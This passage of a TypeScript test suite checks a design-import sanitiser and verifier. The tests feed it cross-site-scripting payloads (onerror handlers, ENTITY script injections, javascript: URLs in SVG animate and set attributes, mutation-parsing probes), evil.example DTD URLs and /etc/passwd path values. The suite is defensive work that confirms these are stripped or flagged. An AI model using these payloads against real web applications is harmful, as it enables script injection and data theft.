      + '<img src="assets/real.png">',
    ).map((r) => r.ref)).toEqual(['assets/real.png']);
    const work = makeTempDir('.tmp-design-rdata-', BATCH_BASE);
    const temp = makeTempDir('design-import-rdata-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><head><title><img src="assets/phantom-title.png"></title></head>'
            + '<body><textarea><img src="assets/phantom-area.png"></textarea></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const verify = verifyBatchStatic(out);
      expect(verify.results.get('Screen1')!.errors).toEqual([]);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('imports JSON ping and srcset lists with entity-encoded separators', () => {
    const work = makeTempDir('.tmp-design-json-entity-', BATCH_BASE);
    const temp = makeTempDir('design-import-json-entity-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const aSvg = svg(10, 10);
      const bSvg = svg(12, 12);
      const json = {
        local: {
          ping: 'assets/a.svg&#32;assets/b.svg',
          srcset: 'assets/a.svg&#32;1x, assets/b.svg&#32;2x',
        },
      };
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: '<!DOCTYPE html><html><body></body></html>' },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: JSON.stringify(json) },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/a.svg', data: aSvg },
        { name: 'Screen1/assets/b.svg', data: bSvg },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const outJson = JSON.parse(readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8'));
      const target = (data: Buffer) => `../_shared/assets/${sharedAssetName(neutralizeSvgExternalUrls(data.toString('utf8')), 'svg')}`;
      expect(outJson.local.ping).toBe(`${target(aSvg)}&#32;${target(bSvg)}`);
      expect(outJson.local.srcset).toBe(`${target(aSvg)}&#32;1x, ${target(bSvg)}&#32;2x`);
      const verify = verifyBatchStatic(out);
      expect(verify.results.get('Screen1')!.errors).toEqual([]);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('drops SVG DOCTYPE internal subsets and ENTITY declarations', () => {
    const entitySvg = '<!DOCTYPE svg [<!ENTITY x "<script>alert(1)</script>">]>'
      + '<svg xmlns="http://www.w3.org/2000/svg"><text>&x;</text></svg>';
    expect(hasSvgScriptElement(entitySvg)).toBe(true);
    const out = neutralizeSvgExternalUrls(entitySvg);
    expect(out).not.toMatch(/DOCTYPE|ENTITY|<script/i);
    expect(out).toContain('<svg');
    expect(findActiveHtmlContent(out)).toEqual([]);
    expect(neutralizeSvgExternalUrls('<!ENTITY x "foo"><svg xmlns="http://www.w3.org/2000/svg"></svg>'))
      .not.toMatch(/ENTITY/i);
  });

  it('rejects SVG DOCTYPE entity payloads in static verification', () => {
    const payload = '<!DOCTYPE svg [<!ENTITY x "<script>alert(1)</script>">]>'
      + '<svg xmlns="http://www.w3.org/2000/svg"><text>&x;</text></svg>';
    expect(checkHtmlWellFormed(payload)).toContain('disallowed DOCTYPE internal subset declaration');
    expect(findActiveHtmlContent(payload).join('\n'))
      .toContain('disallowed DOCTYPE internal subset declaration');
    expect(findActiveHtmlContent('<!ENTITY x "<script>alert(1)</script>">').join('\n'))
      .toContain('disallowed ENTITY declaration');
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><img src="assets/evil.svg"></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/evil.svg': payload,
    });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('disallowed DOCTYPE internal subset declaration');
      expect(errors).toContain('active content in referenced asset Screen1/assets/evil.svg: script element');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('cleans and verifies ftp, ws, and wss external URLs', () => {
    const urls = ['ftp://example/a.png', 'ws://example/b.png', 'wss://example/c.png'];
    expect(findExternalUrls(`x ${urls.join(' ')}`)).toEqual(urls);
    expect(findJsonExternalUrls({
      ftpSrc: urls[0], wsSrc: urls[1], wssSrc: urls[2],
    })).toEqual([
      { path: 'ftpSrc', url: urls[0] },
      { path: 'wsSrc', url: urls[1] },
      { path: 'wssSrc', url: urls[2] },
    ]);
    const cleaned = cleanJsonExternalUrls({
      ftpSrc: urls[0], wsSrc: urls[1], wssSrc: urls[2], keep: '#fff',
    }, () => null);
    expect(cleaned.value).toEqual({ keep: '#fff' });
    expect(cleaned.changes.map((c: { url: string }) => c.url)).toEqual(urls);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        ftpSrc: urls[0], wsSrc: urls[1], wssSrc: urls[2],
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      for (const url of urls) {
        expect(errors).toContain(`external URL in arkUIDSL.json: ${url}`);
      }
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('detects protocol-relative URLs immediately before or followed by a comma', () => {
    for (const input of [
      '//intranet, assets/b.png 2x',
      '//intranet,',
      '<img srcset="//intranet, assets/b.png 2x">',
    ]) {
      expect(findExternalUrls(input)).toEqual(['//intranet']);
      expect(verifyFindExternalUrls(input)).toEqual(['//intranet']);
    }
    expect(findJsonExternalUrls({ srcset: '//intranet, assets/b.png 2x' }))
      .toEqual([{ path: 'srcset', url: '//intranet' }]);
    expect(findJsonExternalUrls({ text: '//intranet,' })).toEqual([]);
    expect(cleanJsonExternalUrls({ srcset: '//intranet, assets/b.png 2x' }, () => null)
      .changes.map((c: { url: string }) => c.url)).toEqual(['//intranet']);
  });

  it('drops HTML DOCTYPE internal subsets and ENTITY declarations', () => {
    const opts = {
      fonts: new Map<string, Buffer>(),
      missingFonts: new Set<string>(),
      sharedFonts: new Map<string, Buffer>(),
    };
    const internal = '<!DOCTYPE html [<!ENTITY x "<script>alert(1)</script>">]>'
      + '<html><body><p>&x;</p></body></html>';
    const fixed = applyHtmlFixes(internal, opts);
    expect(fixed).not.toMatch(/DOCTYPE|ENTITY|<!\[/i);
    expect(fixed).toContain('<html');
    expect(checkHtmlWellFormed(fixed)).toBeNull();
    expect(findActiveHtmlContent(fixed)).toEqual([]);
    const entity = '<!ENTITY x "foo"><html><body></body></html>';
    expect(applyHtmlFixes(entity, opts)).not.toMatch(/ENTITY/i);
    expect(applyHtmlFixes('<!DOCTYPE html><html><body></body></html>', opts)).toContain('<!DOCTYPE html>');
  });

  it('rejects unsafe non-src JSON values and scans other schemes', () => {
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        icon: '/etc/passwd',
        backslash: '..\\..\\secret.png',
        remoteSrc: 'sftp://example/asset.png',
        content: '/usr/local/bin/impl',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('points outside batch: /etc/passwd');
      expect(errors).toContain('points outside batch: ..\\..\\secret.png');
      expect(errors).toContain('is not a local file: sftp://example/asset.png');
      expect(errors).toContain('external URL in arkUIDSL.json: sftp://example/asset.png');
      expect(errors).not.toContain('/usr/local/bin/impl');
      expect(res.globalErrors).toEqual([]);
      expect(extractJsonSrcRefs({ icon: '/etc/passwd' }).map((r) => r.ref))
        .toEqual(['/etc/passwd']);
      expect(findExternalUrls('x sftp://example/a.png git+ssh://example/b.png'))
        .toEqual(['sftp://example/a.png', 'git+ssh://example/b.png']);
      expect(verifyFindExternalUrls('<a href="sftp://example/a.png">x</a>'))
        .toEqual(['sftp://example/a.png']);
      expect(cleanJsonExternalUrls({ src: 'sftp://example/a.png' }, () => null).value).toEqual({});
      expect(cleanJsonExternalUrls({ a: 'sftp://example/a.png' }, () => null).value)
        .toEqual({ a: 'sftp://example/a.png' });
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('detects protocol-relative hosts before punctuation without misreading code comments', () => {
    for (const input of ['//intranet;', '//intranet.', '//intranet,']) {
      expect(findExternalUrls(input)).toEqual(['//intranet']);
      expect(verifyFindExternalUrls(input)).toEqual(['//intranet']);
    }
    expect(findJsonExternalUrls({ text: '//intranet;', srcset: '//intranet.' }))
      .toEqual([{ path: 'srcset', url: '//intranet' }]);
    const dropped = cleanJsonExternalUrls({ text: '//intranet;', srcset: '//intranet.' }, () => null);
    expect(dropped.value).toEqual({ text: '//intranet;' });
    expect(dropped.changes.map((c: { url: string }) => c.url)).toEqual(['//intranet']);
    expect(findExternalUrls('foo()//comment')).toEqual([]);
    expect(findExternalUrls('let a=[]//comment')).toEqual([]);
    expect(findExternalUrls('foo()//intranet')).toEqual([]);
    expect(verifyFindExternalUrls('let a=[]//comment')).toEqual([]);
    expect(findExternalUrls('//intranet')).toEqual(['//intranet']);
  });

  it('rejects DOCTYPE external identifiers and exposes URLs in declarations', () => {
    const opts = {
      fonts: new Map<string, Buffer>(),
      missingFonts: new Set<string>(),
      sharedFonts: new Map<string, Buffer>(),
    };
    const html = '<!DOCTYPE html SYSTEM "https://evil.example/a.dtd">'
      + '<html><body><p>x</p></body></html>';
    expect(findExternalUrls(html)).toContain('https://evil.example/a.dtd');
    const fixed = applyHtmlFixes(html, opts);
    expect(fixed).not.toMatch(/DOCTYPE|SYSTEM|evil\.example/i);
    expect(checkHtmlWellFormed(fixed)).toBeNull();
    expect(findActiveHtmlContent(fixed)).toEqual([]);
    const systemSvg = '<!DOCTYPE svg SYSTEM "https://evil.example/a.dtd">'
      + '<svg xmlns="http://www.w3.org/2000/svg"></svg>';
    expect(neutralizeSvgExternalUrls(systemSvg)).not.toMatch(/DOCTYPE|SYSTEM|evil\.example/i);
    const publicSvg = '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" '
      + '"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg></svg>';
    expect(neutralizeSvgExternalUrls(publicSvg)).not.toMatch(/DOCTYPE|PUBLIC/i);
    expect(applyHtmlFixes(publicSvg, opts)).not.toMatch(/DOCTYPE|PUBLIC/i);
    const root = buildBatch({
      'Screen1/index.html': html,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('disallowed DOCTYPE external identifier declaration');
      expect(errors).toContain('external URL in index.html: https://evil.example/a.dtd');
      expect(res.globalErrors).toEqual([]);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('keeps URLs visible across comment-like markup, SVG text, and JSON strings', () => {
    const opts = {
      fonts: new Map<string, Buffer>(),
      missingFonts: new Set<string>(),
      sharedFonts: new Map<string, Buffer>(),
    };
    const html = '<!DOCTYPE html><html><body>'
      + '<div title="/* https://evil.example/a */">x</div></body></html>';
    expect(findExternalUrls(html)).toContain('https://evil.example/a');
    expect(applyHtmlFixes(html, opts)).not.toContain('evil.example');
    expect(findExternalUrls('/* https://evil.example/ignored */ .a {}')).toEqual([]);
    expect(findExternalUrls('<style>/* https://evil.example/ignored */ .a {}</style>')).toEqual([]);
    expect(findExternalUrls('<svg><text>/* https://evil.example/svg */</text></svg>'))
      .toContain('https://evil.example/svg');
    expect(findJsonExternalUrls({ note: '/* https://evil.example/json */' })).toEqual([]);
    expect(cleanJsonExternalUrls({ note: '/* https://evil.example/json */' }, () => null).value)
      .toEqual({ note: '/* https://evil.example/json */' });
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({ note: '/* https://evil.example/json */' }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n'))
        .not.toContain('external URL in arkUIDSL.json: https://evil.example/json');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('treats whitespace-obfuscated active data URLs as active', () => {
    const active = 'data: text/html,<script>alert(1)</script>';
    expect(isActiveUrlValue(active)).toBe(true);
    expect(findActiveUrlInText(`x ${active}`)).toBe('data:text/html');
    expect(isActiveUrlValue('data:\timage/svg+xml,<svg/>')).toBe(true);
    expect(isActiveUrlValue('data:image/png;base64,AAA')).toBe(false);
    expect(isActiveUrlValue('data:text/plain,hello')).toBe(false);
    const cleaned = cleanJsonExternalUrls({ note: active }, () => null);
    expect(cleaned.value).toEqual({});
    expect(cleaned.changes).toEqual([{ path: 'note', url: 'data:text/html', action: 'dropped' }]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({ note: active }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n'))
        .toContain('active URL in arkUIDSL.json: data:text/html');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('tokenizes JSON ping and srcset lists when scanning and cleaning URLs', () => {
    const input = {
      ping: 'https://a/x, //intranet',
      srcset: 'a.png 1x, //intranet',
      imagesrcset: 'assets/a.png 1x, //intranet 2x',
    };
    expect(findJsonExternalUrls(input)).toEqual([
      { path: 'ping', url: 'https://a/x' },
      { path: 'ping', url: '//intranet' },
      { path: 'srcset', url: '//intranet' },
      { path: 'imagesrcset', url: '//intranet' },
    ]);
    const cleaned = cleanJsonExternalUrls(
      {
        ping: 'https://a/x, //intranet',
        srcset: 'a.png 1x, //intranet 2x',
        imagesrcset: 'assets/a.png 1x, //intranet',
      },
      (name) => `../_shared/assets/${name}`,
    );
    expect(cleaned.value).toEqual({
      ping: '../_shared/assets/x, ../_shared/assets/intranet',
      srcset: 'a.png 1x, ../_shared/assets/intranet 2x',
      imagesrcset: 'assets/a.png 1x, ../_shared/assets/intranet',
    });
    expect(cleaned.changes).toEqual([
      { path: 'ping', url: 'https://a/x', action: 'rewritten', target: '../_shared/assets/x' },
      { path: 'ping', url: '//intranet', action: 'rewritten', target: '../_shared/assets/intranet' },
      { path: 'srcset', url: '//intranet', action: 'rewritten', target: '../_shared/assets/intranet' },
      { path: 'imagesrcset', url: '//intranet', action: 'rewritten', target: '../_shared/assets/intranet' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        ping: 'https://a/x, //intranet',
        srcset: 'a.png 1x, //intranet',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/a.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('external URL in arkUIDSL.json: https://a/x');
      expect(errors).toContain('external URL in arkUIDSL.json: //intranet');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('keeps URL punctuation and srcset separators after JSON cleaning', () => {
    expect(findExternalUrls('see https://cdn.example/x.png,')).toEqual(['https://cdn.example/x.png']);
    const resolved = cleanJsonExternalUrls({
      text: 'see https://cdn.example/x.png,',
      srcset: 'https://cdn.example/x.png, https://cdn.example/y.png 2x',
      ping: 'https://cdn.example/x.png;',
    }, (name) => `../_shared/assets/${name}`);
    expect(resolved.value).toEqual({
      text: 'see https://cdn.example/x.png,',
      srcset: '../_shared/assets/x.png, ../_shared/assets/y.png 2x',
      ping: '../_shared/assets/x.png;',
    });
    expect(resolved.changes.map((change: { url: string }) => change.url))
      .toEqual(['https://cdn.example/x.png', 'https://cdn.example/y.png', 'https://cdn.example/x.png']);
  });

  it('scans single-slash file and special-scheme URLs', () => {
    for (const url of ['file:/etc/passwd', 'file:///etc/passwd', 'ftp:/etc/passwd', 'ws:/host/x', 'wss:/host/x']) {
      expect(findExternalUrls(`x ${url} y`)).toEqual([url]);
      expect(verifyFindExternalUrls(`x ${url} y`)).toEqual([url]);
      expect(findJsonExternalUrls({ nested: { src: url } }))
        .toEqual([{ path: 'nested.src', url }]);
    }
    const cleaned = cleanJsonExternalUrls({ src: 'file:/etc/passwd' }, (name) => `../_shared/assets/${name}`);
    expect(cleaned.value).toEqual({ src: '../_shared/assets/passwd' });
    expect(cleaned.changes).toEqual([
      { path: 'src', url: 'file:/etc/passwd', action: 'rewritten', target: '../_shared/assets/passwd' },
    ]);
    expect(cleanJsonExternalUrls({ src: 'file:/etc/passwd' }, () => null).value).toEqual({});
  });

  it('scans zero-slash and backslash file and special-scheme URLs', () => {
    const urls = [
      ['file:\\etc\\passwd', 'file:/etc/passwd'],
      ['ftp:\\host\\x', 'ftp:/host/x'],
      ['ws:\\host\\x', 'ws:/host/x'],
      ['file:etc/passwd', 'file:etc/passwd'],
      ['ftp:host/x', 'ftp:host/x'],
    ];
    for (const [url, normalized] of urls) {
      expect(findExternalUrls(`x ${url} y`)).toEqual([normalized]);
      expect(verifyFindExternalUrls(`x ${url} y`)).toEqual([normalized]);
      expect(findJsonExternalUrls({ nested: { src: url } }))
        .toEqual([{ path: 'nested.src', url: normalized }]);
    }
    const cleaned = cleanJsonExternalUrls(
      { src: 'file:\\etc\\passwd', ping: 'ftp:\\host\\pic.png assets/a.png' },
      (name) => `../_shared/assets/${name}`,
    );
    expect(cleaned.value).toEqual({
      src: '../_shared/assets/passwd',
      ping: '../_shared/assets/pic.png assets/a.png',
    });
    expect(cleaned.changes).toEqual([
      { path: 'src', url: 'file:/etc/passwd', action: 'rewritten', target: '../_shared/assets/passwd' },
      {
        path: 'ping',
        url: 'ftp:/host/pic.png',
        action: 'rewritten',
        target: '../_shared/assets/pic.png',
      },
    ]);
    expect(transformExternalUrls(
      '<img src="ftp:\\host\\pic.png">',
      () => '/local.png',
    )).toBe('<img src="/local.png">');
    const fixed = applyHtmlFixes(
      '<!DOCTYPE html><html><body><img src="ftp:\\host\\pic.png"><a href="ws:\\host\\x">x</a></body></html>',
      {
        fonts: new Map<string, Buffer>(),
        missingFonts: new Set<string>(),
        sharedFonts: new Map<string, Buffer>(),
        resolveRemote: (name: string) => (name === 'pic.png' ? '../_shared/assets/pic.svg' : null),
      },
    );
    expect(fixed).toContain('../_shared/assets/pic.svg');
    expect(fixed).not.toMatch(/ftp:|ws:|host/i);
    expect(findExternalUrls(fixed)).toEqual([]);
  });

  it('rejects existing regular files as output and temp roots', () => {
    const work = makeTempDir('.tmp-design-roots-', BATCH_BASE);
    const tempWork = makeTempDir('design-roots-temp-', TEMP_BASE);
    try {
      const out = join(work, 'out');
      const temp = join(tempWork, 'temp');
      const outFile = join(work, 'README.md');
      const tempFile = join(tempWork, 'temp-file');
      writeFileSync(outFile, 'keep');
      writeFileSync(tempFile, 'keep-temp');
      const baseOptions = {
        root: process.cwd(),
        home: '/home/user',
        batchBase: work,
        tempBase: tempWork,
      };
      expect(() => assertSafeRoots({
        ...baseOptions, outRoot: outFile, tempRoot: temp,
      })).toThrow(/not a directory/);
      expect(readFileSync(outFile, 'utf8')).toBe('keep');
      expect(() => assertSafeRoots({
        ...baseOptions, outRoot: out, tempRoot: tempFile,
      })).toThrow(/not a directory/);
      expect(readFileSync(tempFile, 'utf8')).toBe('keep-temp');
      const staging = join(work, 'staging');
      mkdirSync(staging, { recursive: true });
      expect(() => installOutput(staging, outFile)).toThrow(/not a directory/);
      expect(readFileSync(outFile, 'utf8')).toBe('keep');
      expect(assertSafeRoots({
        ...baseOptions, outRoot: out, tempRoot: temp,
      })).toEqual({ outRoot: out, tempRoot: temp });
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(tempWork, { recursive: true, force: true });
    }
  });

  it('scans URLs after RCDATA text and inside fake style text', () => {
    const probe = '<textarea><style></textarea>/*<img src="https://evil.example/a">*/';
    expect(findExternalUrls(probe)).toEqual(['https://evil.example/a']);
    expect(verifyFindExternalUrls(probe)).toEqual(['https://evil.example/a']);
    const transformed = transformExternalUrls(probe, () => '/local.png');
    expect(transformed).not.toContain('evil.example');
    expect(transformed).toContain('/local.png');
    const fakeStyle = '<textarea><style>/*<img src="https://evil.example/b">*/</style></textarea>';
    expect(findExternalUrls(fakeStyle)).toEqual(['https://evil.example/b']);
    const fakeTitle = '<title><style></title><img src="https://evil.example/d">';
    expect(findExternalUrls(fakeTitle)).toEqual(['https://evil.example/d']);
    expect(findExternalUrls('<style>/*<img src="https://evil.example/c">*/</style>')).toEqual([]);
    const namespacedStyle = '<x:style>/* https://evil.example/e */</x:style>';
    expect(findExternalUrls(namespacedStyle)).toEqual(['https://evil.example/e']);
    expect(verifyFindExternalUrls(namespacedStyle)).toEqual(['https://evil.example/e']);
    const transformedNamespaced = transformExternalUrls(namespacedStyle, () => '/local.png');
    expect(transformedNamespaced).not.toContain('evil.example');
    expect(transformedNamespaced).toContain('/local.png');
  });

  it('extracts and verifies JSON array references with inherited parent keys', () => {
    expect(extractJsonSrcRefs({
      src: ['assets/a.png', { src: 'assets/b.png' }],
      ping: ['assets/p.png assets/q.png'],
      srcset: ['assets/s.png 1x, assets/t.png 2x'],
      nested: [{ backgroundImage: 'assets/bg.png' }],
    })).toEqual([
      { ref: 'assets/a.png', kind: 'arkUIDSL src' },
      { ref: 'assets/b.png', kind: 'arkUIDSL src' },
      { ref: 'assets/p.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/q.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/s.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/t.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/bg.png', kind: 'arkUIDSL asset' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        src: ['assets/missing.svg'],
        nested: [{ src: ['assets/missing-nested.svg'] }],
        ping: ['../_shared/assets/missing-ping.svg', 'assets/a.svg'],
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/a.svg': svg(1, 1),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('missing file: assets/missing.svg');
      expect(errors).toContain('missing file: assets/missing-nested.svg');
      expect(errors).toContain('missing file: ../_shared/assets/missing-ping.svg');
      expect(errors).not.toContain('missing file: assets/a.svg');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('treats non-DOCTYPE declarations and PIs in HTML as bogus comments', () => {
    const payloads = [
      '<!foo "><img src=x onerror=alert(1)>">',
      '<?foo "><img src=x onerror=alert(1)>">',
    ];
    for (const payload of payloads) {
      const html = `<!DOCTYPE html><html><body>${payload}</body></html>`;
      expect(checkHtmlWellFormed(html)).toBeNull();
      expect(findActiveHtmlContent(html).join('\n')).toMatch(/event handler onerror/);
      const root = buildBatch({
        'Screen1/index.html': html,
        'Screen1/arkUIDSL.json': '{}',
        'Screen1/screenshot.png': verifyPng(10, 10),
      }, { dirs: ['_shared/assets'] });
      try {
        const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
        expect(errors).toMatch(/event handler onerror/);
      } finally {
        rmSync(root, { recursive: true, force: true });
      }
    }
  });

  it('does not treat malformed self-closing tags as self-closing', () => {
    const probes = [
      '<svg/ ><title><img src=x onerror="window.__x=5"></title></svg>',
      '<svg/ ><textarea><img src=x onerror="window.__x=6"></textarea></svg>',
      '<svg/\n><title><img src=x onerror="window.__x=7"></title></svg>',
      '<svg/ ><title><script>window.__x=8</script></title></svg>',
    ];
    for (const probe of probes) {
      const html = `<!DOCTYPE html><html><body>${probe}</body></html>`;
      const active = findActiveHtmlContent(html).join('\n');
      expect(active).toMatch(/event handler onerror|inline script content/);
    }
    expect(extractHtmlRefs('<svg/ ><title><img src="../_shared/assets/a.png"></title></svg>'))
      .toContainEqual({ ref: '../_shared/assets/a.png', kind: 'img src' });
  });

  it('inherits foreign namespaces inside SVG and MathML children', () => {
    const probes = [
      '<svg><math><mtext><title><img src=x onerror="window.__x=12"></title></mtext></math></svg>',
      '<svg><math><mtext><title><script>window.__x=13</script></title></mtext></math></svg>',
    ];
    for (const probe of probes) {
      const html = `<!DOCTYPE html><html><body>${probe}</body></html>`;
      expect(checkHtmlWellFormed(html)).toBeNull();
      const active = findActiveHtmlContent(html).join('\n');
      expect(active).toMatch(/event handler onerror|inline script content/);
    }
  });

  it('scans semicolon-separated SMIL values and to attributes for active URLs', () => {
    const html = '<!DOCTYPE html><html><body>'
      + '<svg xmlns="http://www.w3.org/2000/svg"><a href="#">'
      + '<animate attributeName="href" values="#;javascript:window.__x=23" dur="1s"/>'
      + '<animate attributeName="href" values="https://example.com/;javascript:window.__x=24" dur="1s"/>'
      + '<set attributeName="href" to="javascript:window.__x=25"/>'
      + '</a></svg></body></html>';
    expect(checkHtmlWellFormed(html)).toBeNull();
    const active = findActiveHtmlContent(html).join('\n');
    expect(active).toContain('active URL in <animate values>');
    expect(active).toContain('active URL in <set to>');
    const root = buildBatch({
      'Screen1/index.html': html,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('active URL in <animate values>');
      expect(errors).toContain('active URL in <set to>');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('pins tailwind-play.js by content hash independent of the batch root', () => {
    const pinnedTailwind = readFileSync(resolve(process.cwd(), 'docs/ui/source/1230/_shared/tailwind-play.js'));
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><head><script src="../_shared/tailwind-play.js"></script></head><body></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/tailwind-play.js': pinnedTailwind,
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors).toEqual([]);
      expect(res.globalErrors).toEqual([]);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('keeps data URI srcset payload commas in HTML and JSON tokens', () => {
    const target = '../_shared/assets/a.png';
    const dataToken = 'data:image/svg+xml,assets/a.png';
    const html = rewriteAssetRefs(
      `<img srcset="${dataToken} 1x, assets/a.png 2x">`,
      'a.png',
      target,
    );
    expect(html).toBe(`<img srcset="${dataToken} 1x, ${target} 2x">`);
    const jsonInput = JSON.stringify({ srcset: `${dataToken} 1x, assets/a.png 2x` });
    const json = JSON.parse(rewriteAssetRefs(jsonInput, 'a.png', target));
    expect(json.srcset).toBe(`${dataToken} 1x, ${target} 2x`);
  });

  it('exposes XML declaration helpers from the type declarations', () => {
    expect(findXmlTagEnd('<a b="x>y">', 0)).toBe(10);
    const declaration = '<!DOCTYPE svg [<!ENTITY x "y">]>';
    expect(findXmlDeclarationEnd(declaration, 0)).toBe(declaration.length - 1);
    expect(isUnsafeXmlDeclaration(declaration)).toBe(true);
  });

  it('accepts only a plain HTML DOCTYPE during import and verification', () => {
    const opts = {
      fonts: new Map<string, Buffer>(),
      missingFonts: new Set<string>(),
      sharedFonts: new Map<string, Buffer>(),
    };
    const payload = '<!DOCTYPE html "><img src=x onerror="window.__x=11">">';
    const fixed = applyHtmlFixes(`${payload}<html><body></body></html>`, opts);
    expect(fixed).not.toMatch(/onerror|window\.__x/);
    expect(findActiveHtmlContent(fixed)).not.toContainEqual(expect.stringMatching(/onerror/));
    const html = `<!DOCTYPE html><html><body>${payload}</body></html>`;
    expect(findActiveHtmlContent(html).join('\n')).toMatch(/event handler onerror/);
    const root = buildBatch({
      'Screen1/index.html': html,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/event handler onerror/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('treats PIs and non-special declarations as bogus comments in foreign namespaces', () => {
    for (const payload of [
      '<svg><?foo "><img src=x onerror="window.__x=1">"></svg>',
      '<svg><!foo "><img src=x onerror="window.__x=5">"></svg>',
    ]) {
      const html = `<!DOCTYPE html><html><body>${payload}</body></html>`;
      expect(findActiveHtmlContent(html).join('\n')).toMatch(/event handler onerror/);
    }
  });

  it('does not treat a trailing slash in an unquoted attribute value as self-closing', () => {
    const html = '<!DOCTYPE html><html><body>'
      + '<svg x=y/><title><img src=x onerror="window.__x=2"></title></body></html>';
    expect(findActiveHtmlContent(html).join('\n')).toMatch(/event handler onerror/);
  });

  it('keeps mglyph and malignmark children of MathML text integration points in MathML', () => {
    for (const child of ['mglyph', 'malignmark']) {
